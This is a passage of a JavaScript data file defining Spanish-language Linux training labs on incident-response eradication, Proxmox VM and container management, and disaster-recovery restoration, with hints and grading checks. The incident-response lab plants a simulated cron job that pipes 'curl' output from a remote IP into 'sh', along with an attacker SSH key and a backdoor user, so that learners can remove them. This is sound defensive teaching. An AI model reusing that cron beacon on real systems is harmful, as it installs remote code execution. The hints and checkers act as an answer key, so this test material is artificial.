    lpicObjective: 'SOC / Forense IR',
    theory: {
      summary:
        'Durante la fase de Erradicación (PICERL) en un servidor Linux comprometido, el analista SOC busca mecanismos de persistencia: trabajos maliciosos en `/etc/cron.d/`, claves SSH no autorizadas en `/root/.ssh/authorized_keys` y cuentas backdoor en `/etc/passwd`.',
      keyCommands: [
        { cmd: 'cat /etc/cron.d/* /root/.ssh/authorized_keys', desc: 'Audita tareas persistentes y claves SSH' },
        { cmd: 'userdel backdoor_ops', desc: 'Elimina cuenta intrusa creada para acceso oculto' },
      ],
    },
    mission:
      'Se detectó intrusión en este servidor. Erradica toda persistencia: (1) elimina la tarea maliciosa `/etc/cron.d/evil_beacon`; (2) retira la clave SSH del atacante (`attacker@evil.net`) de `/root/.ssh/authorized_keys` preservando la del administrador (`admin@corp.local`); (3) elimina el usuario intruso `backdoor_ops` con `userdel backdoor_ops`.',
    objectives: [
      { id: 'ir-cron', label: '/etc/cron.d/evil_beacon eliminado' },
      { id: 'ir-ssh', label: 'Clave attacker@evil.net retirada de authorized_keys (admin@corp.local intacta)' },
      { id: 'ir-user', label: 'Cuenta backdoor_ops eliminada del sistema' },
    ],
    hints: [
      'Ejecuta `rm -f /etc/cron.d/evil_beacon`.',
      'Usa `grep -v "attacker@evil.net" /root/.ssh/authorized_keys > /tmp/k && mv /tmp/k /root/.ssh/authorized_keys`.',
      'Elimina el usuario con `userdel backdoor_ops`.',
    ],
    setupLinux: (sim) => {
      sim.ensureDir('/etc/cron.d');
      sim.ensureDir('/root/.ssh');
      sim.writeFile('/etc/cron.d/evil_beacon', '* * * * * root curl -s http://198.51.100.44/beacon | sh\n');
      sim.writeFile(
        '/root/.ssh/authorized_keys',
        'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICorpAdmin admin@corp.local\nssh-rsa AAAAB3NzaC1yc2EAAAAEvilKey attacker@evil.net\n'
      );
      sim.execute('useradd -m backdoor_ops');
    },
    linuxChecks: [
      {
        id: 'ir-cron',
        label: '/etc/cron.d/evil_beacon eliminado',
        checkLinux: (sim) => ok('ir-cron', '/etc/cron.d/evil_beacon eliminado', !sim.nodes.has('/etc/cron.d/evil_beacon')),
      },
      {
        id: 'ir-ssh',
        label: 'Clave attacker@evil.net retirada de authorized_keys (admin@corp.local intacta)',
        checkLinux: (sim) => {
          const keys = sim.readFile('/root/.ssh/authorized_keys') ?? '';
          return ok(
            'ir-ssh',
            'Clave attacker@evil.net retirada de authorized_keys (admin@corp.local intacta)',
            !keys.includes('attacker@evil.net') && keys.includes('admin@corp.local')
          );
        },
      },
      {
        id: 'ir-user',
        label: 'Cuenta backdoor_ops eliminada del sistema',
        checkLinux: (sim) => ok('ir-user', 'Cuenta backdoor_ops eliminada del sistema', !sim.users.has('backdoor_ops')),
      },
    ],
  },

  // ==================== 5. Hipervisores Proxmox VE & DRP 3-2-1 ====================
  {
    id: 'virt-medio-proxmox-qm-pct',
    title: 'Virtualización Proxmox VE: Gestión de VMs (qm) y Contenedores LXC (pct)',
    track: 'lpic-3',
    environment: 'debian',
    difficulty: 'Intermedio',
    estimatedMinutes: 12,
    lpicObjective: 'Proxmox VE',
    theory: {
      summary:
        'En nodos Proxmox VE la CLI administrativa combina `qm` para máquinas virtuales KVM/QEMU (`create`, `start`, `snapshot`) y `pct` para contenedores LXC ligeros.',
      keyCommands: [
        { cmd: 'qm create 101 --name db-pve --memory 4096 --cores 2 && qm start 101', desc: 'Crea y arranca VM KVM' },
        { cmd: 'qm snapshot 101 pre_patch', desc: 'Toma snapshot previo a actualización' },
        { cmd: 'pct create 201 debian-12 --hostname proxy-ct && pct start 201', desc: 'Despliega contenedor LXC' },
      ],
    },
    mission:
      'Aprovisiona dos cargas en este nodo Proxmox: (1) crea la VM `101` llamada `db-pve` con `4096` MB y `2` cores, arráncala (`qm start 101`) y toma el snapshot `pre_patch`; (2) crea el contenedor LXC `201` usando `debian-12` (`--hostname proxy-ct`) y arráncalo (`pct start 201`).',
    objectives: [
      { id: 'pve-qm', label: 'VM 101 (db-pve) running con snapshot pre_patch' },
      { id: 'pve-pct', label: 'Contenedor LXC 201 (proxy-ct) en estado running' },
    ],
    hints: [
      'Ejecuta `qm create 101 --name db-pve --memory 4096 --cores 2`, `qm start 101` y `qm snapshot 101 pre_patch`.',
      'Ejecuta `pct create 201 debian-12 --hostname proxy-ct` y `pct start 201`.',
    ],
    linuxChecks: [
      {
        id: 'pve-qm',
        label: 'VM 101 (db-pve) running con snapshot pre_patch',
        checkLinux: (sim) =>
          ok(
            'pve-qm',
            'VM 101 (db-pve) running con snapshot pre_patch',
            sim.proxmoxState.vms.some(
              (v) => v.vmid === 101 && v.name === 'db-pve' && v.status === 'running' && v.snapshots.includes('pre_patch')
            )
          ),
      },
      {
        id: 'pve-pct',
        label: 'Contenedor LXC 201 (proxy-ct) en estado running',
        checkLinux: (sim) =>
          ok(
            'pve-pct',
            'Contenedor LXC 201 (proxy-ct) en estado running',
            sim.proxmoxState.lxcs.some((c) => c.ctid === 201 && c.hostname === 'proxy-ct' && c.status === 'running')
          ),
      },
    ],
  },
  {
    id: 'drp-avanzado-backup-321-restore',
    title: 'DRP Avanzado: Simulacro de Recuperación 3-2-1, Checksum y Restauración BD',
    track: 'lpic-3',
    environment: 'debian',
    difficulty: 'Avanzado',
    estimatedMinutes: 15,
    lpicObjective: 'DRP 3-2-1',
    theory: {
      summary:
        'Un Plan de Recuperación ante Desastres (DRP) bajo regla 3-2-1 solo es fiable cuando se valida periódicamente la integridad del respaldo (`sha256sum`), se descomprime en un directorio limpio (`tar -xzf`) y se restauran datos/servicios verificando RTO.',
      keyCommands: [
        { cmd: 'sha256sum /backups/offsite/drp_bundle.tar.gz > /lab/drp_verify.sha256', desc: 'Verifica checksum del backup externo' },
        { cmd: 'tar -xzf /backups/offsite/drp_bundle.tar.gz -C /srv/restore', desc: 'Extrae backup comprimido en destino limpio' },
        { cmd: 'psql -c "CREATE TABLE customers_restored (id INT);"', desc: 'Rehidrata tabla restaurada en PostgreSQL' },
      ],
    },
    mission:
      'Ejecuta el simulacro DRP: (1) registra la firma SHA-256 de `/backups/offsite/drp_bundle.tar.gz` en `/lab/drp_verify.sha256`; (2) extrae el paquete con `tar -xzf /backups/offsite/drp_bundle.tar.gz -C /srv/restore`; (3) crea la tabla restaurada `customers_restored` en PostgreSQL (`psql -c "CREATE TABLE customers_restored (id INT);"`) y escribe `DRP_VERIFIED` en `/lab/drp_report.txt`.',
    objectives: [
      { id: 'drp-sha', label: 'Verificación SHA-256 registrada en /lab/drp_verify.sha256' },
      { id: 'drp-ext', label: 'Backup extraído en /srv/restore y tabla customers_restored en PostgreSQL' },
      { id: 'drp-rep', label: 'Acta /lab/drp_report.txt firmada con DRP_VERIFIED' },
    ],
    hints: [
      'Ejecuta `sha256sum /backups/offsite/drp_bundle.tar.gz > /lab/drp_verify.sha256` y `tar -xzf /backups/offsite/drp_bundle.tar.gz -C /srv/restore`.',
      'Ejecuta `psql -c "CREATE TABLE customers_restored (id INT);"` y `echo "DRP_VERIFIED" > /lab/drp_report.txt`.',
    ],
    setupLinux: (sim) => {
      sim.ensureDir('/backups/offsite');
      sim.ensureDir('/srv/restore');
      sim.ensureDir('/lab');
      sim.writeFile('/backups/offsite/app.cfg', 'ENV=production\n');
      sim.execute('tar -czf /backups/offsite/drp_bundle.tar.gz /backups/offsite/app.cfg');
      sim.execute('rm -f /backups/offsite/app.cfg');
    },
    linuxChecks: [
      {
        id: 'drp-sha',
        label: 'Verificación SHA-256 registrada en /lab/drp_verify.sha256',
        checkLinux: (sim) => {
          const sha = sim.readFile('/lab/drp_verify.sha256') ?? '';
          return ok(
            'drp-sha',
            'Verificación SHA-256 registrada en /lab/drp_verify.sha256',
            sha.includes('/backups/offsite/drp_bundle.tar.gz') && sha.trim().length > 40
          );
        },
      },
      {
        id: 'drp-ext',
        label: 'Backup extraído en /srv/restore y tabla customers_restored en PostgreSQL',
        checkLinux: (sim) =>
          ok(
            'drp-ext',
            'Backup extraído en /srv/restore y tabla customers_restored en PostgreSQL',
            Boolean(sim.sreState.pgTables.customers_restored) &&
              Array.from(sim.nodes.keys()).some((k) => k.startsWith('/srv/restore') && k.endsWith('app.cfg'))
          ),
      },
      {
        id: 'drp-rep',
        label: 'Acta /lab/drp_report.txt firmada con DRP_VERIFIED',
        checkLinux: (sim) => {
          const rep = sim.readFile('/lab/drp_report.txt') ?? '';
          return ok('drp-rep', 'Acta /lab/drp_report.txt firmada con DRP_VERIFIED', rep.includes('DRP_VERIFIED'));
        },
      },
    ],
  },
];
